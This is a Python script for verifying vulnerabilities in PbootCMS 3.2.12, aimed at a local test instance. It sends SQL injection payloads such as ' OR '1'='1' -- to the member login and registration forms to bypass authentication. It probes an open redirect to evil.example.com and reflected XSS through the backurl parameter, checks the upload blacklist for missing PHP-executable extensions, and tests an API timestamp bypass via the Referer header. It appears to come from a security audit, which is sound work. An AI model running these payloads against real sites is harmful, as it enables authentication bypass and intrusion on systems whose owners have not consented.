# -*- coding: utf-8 -*-
"""
PbootCMS 3.2.12 - 动态漏洞验证 (全合一)
适配兼容模式URL (?member/login)
"""
import requests
import sys
import time
import io

BASE = "http://localhost:8888"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"})
S.proxies = {"http": None, "https": None}
S.trust_env = False


def sep(title):
    print("\n" + "=" * 64)
    print(f"  {title}")
    print("=" * 64)


# ==================== VULN-01  SQL Injection Login ====================
def test_vuln01():
    sep("VULN-01: SQL Injection - Member Login (CRITICAL)")

    login_url = f"{BASE}/index.php?member/login"
    page = S.get(f"{BASE}/index.php?member/login", timeout=10)
    print(f"[*] Login page: HTTP {page.status_code}, length={len(page.text)}")

    payloads = [
        ("OR-based comment",   "' OR '1'='1' -- ",   "anything"),
        ("OR-based inline",    "' OR '1'='1",        "anything"),
        ("Single quote test",  "admin'",             "test"),
    ]

    for name, user, pwd in payloads:
        print(f"\n[*] Payload: {name}")
        print(f"    username = {user}")
        data = {"username": user, "password": pwd, "checkcode": ""}
        try:
            r = S.post(login_url, data=data, timeout=10, allow_redirects=False)
        except Exception as e:
            print(f"    [!] Request error: {e}")
            continue

        body = r.text
        status = r.status_code
        loc = r.headers.get("Location", "")
        print(f"    HTTP {status}  len={len(body)}")
        if loc:
            print(f"    Location: {loc}")

        # Success indicators
        if any(kw in body for kw in ["ucenter", "pboot_uid"]) or \
           any(kw in loc  for kw in ["ucenter", "member"]):
            print(f"    [!!!] AUTH BYPASS SUCCESS!")
            return True

        # SQL error indicators
        sql_errs = ["SQL syntax", "sqlite3", "SQLSTATE", "unrecognized token",
                     "near \"", "database is locked", "no such column"]
        for err in sql_errs:
            if err.lower() in body.lower():
                print(f"    [!!!] SQL Error leaked: '{err}'")
                return True

        # Check the difference between normal wrong password vs injected
        if "not exist" not in body.lower() and "does not exist" not in body.lower():
            snippet = body[:300].replace("\n", " ").strip()
            print(f"    [?] Response snippet: {snippet[:200]}")

    # Comparison test: normal vs injected
    print("\n[*] Differential test: normal user vs injected")
    r_normal = S.post(login_url, data={"username": "nonexistentuser123", "password": "x", "checkcode": ""}, timeout=10)
    r_inject = S.post(login_url, data={"username": "' OR '1'='1' -- ", "password": "x", "checkcode": ""}, timeout=10)

    print(f"    Normal response length: {len(r_normal.text)}")
    print(f"    Inject response length: {len(r_inject.text)}")

    n_has_notexist = any(kw in r_normal.text for kw in ["不存在", "not exist", "账号不存在"])
    i_has_notexist = any(kw in r_inject.text for kw in ["不存在", "not exist", "账号不存在"])

    print(f"    Normal says 'not exist': {n_has_notexist}")
    print(f"    Inject says 'not exist': {i_has_notexist}")

    if n_has_notexist and not i_has_notexist:
        print(f"    [!!!] DIFFERENTIAL CONFIRMED: injection bypassed username check!")
        # Check what the inject response says
        for kw in ["密码错误", "密码", "password", "登录成功", "验证码"]:
            if kw in r_inject.text:
                print(f"    [!!!] Inject response contains: '{kw}'")
        return True

    n_has_pwd = any(kw in r_normal.text for kw in ["密码错误", "账号密码错误"])
    i_has_pwd = any(kw in r_inject.text for kw in ["密码错误", "账号密码错误"])
    if not n_has_notexist and i_has_pwd:
        print(f"    [!!!] Inject reached password check phase - SQL injection confirmed!")
        return True

    if len(r_normal.text) != len(r_inject.text):
        diff = abs(len(r_normal.text) - len(r_inject.text))
        if diff > 20:
            print(f"    [!] Response length differs by {diff} bytes - possible injection")

    return False


# ==================== VULN-02  SQL Injection Register ====================
def test_vuln02():
    sep("VULN-02: SQL Injection - Member Register (CRITICAL)")

    reg_url = f"{BASE}/index.php?member/register"
    page = S.get(reg_url, timeout=10)
    print(f"[*] Register page: HTTP {page.status_code}")

    payload_user = "test' OR '1'='1"
    data = {
        "username": payload_user,
        "password": "Test123456",
        "rpassword": "Test123456",
        "checkcode": "",
    }
    print(f"[*] Payload username: {payload_user}")
    r = S.post(reg_url, data=data, timeout=10)
    body = r.text
    print(f"    HTTP {r.status_code}  len={len(body)}")

    # If it says "already registered" with our injection, it found a record => SQLi works
    if any(kw in body for kw in ["已被注册", "已注册", "already"]):
        print(f"    [!!!] Injection returned 'already registered' - SQLi CONFIRMED!")
        return True

    sql_errs = ["SQL syntax", "sqlite3", "SQLSTATE", "unrecognized token", "near \""]
    for err in sql_errs:
        if err.lower() in body.lower():
            print(f"    [!!!] SQL Error: '{err}' - SQLi CONFIRMED!")
            return True

    for kw in ["不能为空", "特殊字符", "验证码", "关闭注册"]:
        if kw in body:
            print(f"    [-] Response: '{kw}'")

    return False


# ==================== VULN-05  XSS / Open Redirect ====================
def test_vuln05():
    sep("VULN-05: XSS / Open Redirect via backurl (HIGH)")

    # Test open redirect
    test_url = f"{BASE}/index.php?member/login&backurl=https://evil.example.com"
    r = S.get(test_url, timeout=10)
    if "https://evil.example.com" in r.text:
        print(f"[!!!] Open Redirect CONFIRMED!")
        print(f"      External URL found in page source")
        idx = r.text.find("https://evil.example.com")
        ctx = r.text[max(0,idx-50):idx+80].replace("\n"," ")
        print(f"      Context: ...{ctx}...")
        return True
    else:
        print(f"[-] External URL not reflected in login page")

    # Test XSS via backurl
    xss_url = f'{BASE}/index.php?member/login&backurl="><script>alert(1)</script>'
    r2 = S.get(xss_url, timeout=10)
    if "<script>alert(1)</script>" in r2.text:
        print(f"[!!!] XSS CONFIRMED! Unescaped script tag in response")
        return True
    else:
        print(f"[-] Script tag was filtered/escaped")

    return False


# ==================== VULN-04  Upload Blacklist (static) ====================
def test_vuln04_static():
    sep("VULN-04: Upload Blacklist Bypass (HIGH) - Static Check")

    try:
        with open("core/function/file.php", "r", encoding="utf-8", errors="ignore") as f:
            content = f.read()
    except FileNotFoundError:
        print("[!] core/function/file.php not found, skipping")
        return False

    import re
    m = re.search(r"\$black\s*=\s*array\((.*?)\);", content, re.DOTALL)
    if not m:
        print("[!] Blacklist not found")
        return False

    blacklist = re.findall(r"'(\w+)'", m.group(1))
    print(f"[*] Current blacklist ({len(blacklist)}): {', '.join(blacklist)}")

    missing = []
    for ext, desc in [("pht","Apache PHP"), ("phar","PHP Archive"),
                       ("php7","PHP 7.x"), ("shtml","SSI"), ("cgi","CGI")]:
        if ext not in blacklist:
            missing.append(ext)
            print(f"    [!!!] MISSING: .{ext} ({desc})")

    if missing:
        print(f"\n    [!!!] {len(missing)} dangerous extensions can bypass blacklist!")
        return True
    return False


# ==================== VULN-08  API Timestamp Bypass ====================
def test_vuln08():
    sep("VULN-08: API Timestamp Validation Bypass (MEDIUM)")

    api_url = f"{BASE}/api.php?list"
    old_ts = "1000000000"
    sig = ""

    # Without referer - should fail with old timestamp
    r1 = S.get(f"{api_url}&appid=test&timestamp={old_ts}&signature=xxx", timeout=10)
    print(f"[*] Without Referer + old timestamp:")
    print(f"    HTTP {r1.status_code}  body={r1.text[:200]}")

    # With site referer - should bypass timestamp check
    headers = {"Referer": f"{BASE}/"}
    r2 = S.get(f"{api_url}&appid=test&timestamp={old_ts}&signature=xxx",
               headers=headers, timeout=10)
    print(f"\n[*] With Referer={BASE}/ + old timestamp:")
    print(f"    HTTP {r2.status_code}  body={r2.text[:200]}")

    if r1.text != r2.text:
        print(f"\n    [!] Different responses - Referer affects validation")
        return True

    return False


# ==================== Main ====================
if __name__ == "__main__":
    print("=" * 64)
    print("  PbootCMS 3.2.12 Dynamic Vulnerability Verification")
    print(f"  Target: {BASE}")
    print("=" * 64)

    # Quick connectivity check
    try:
        r = S.get(BASE, timeout=10)
        print(f"\n[+] Site reachable: HTTP {r.status_code}")
    except Exception as e:
        print(f"\n[!] Cannot connect: {e}")
        sys.exit(1)

    results = {}
    results["VULN-01 SQLi Login"]     = test_vuln01()
    results["VULN-02 SQLi Register"]  = test_vuln02()
    results["VULN-04 Upload Bypass"]  = test_vuln04_static()
    results["VULN-05 XSS/Redirect"]   = test_vuln05()
    results["VULN-08 API Timestamp"]  = test_vuln08()

    sep("FINAL RESULTS")
    for name, ok in results.items():
        icon = "[VULNERABLE]" if ok else "[NOT CONFIRMED]"
        print(f"  {icon:18s} {name}")
    confirmed = sum(1 for v in results.values() if v)
    print(f"\n  Total: {confirmed}/{len(results)} vulnerabilities confirmed")
    print("=" * 64)
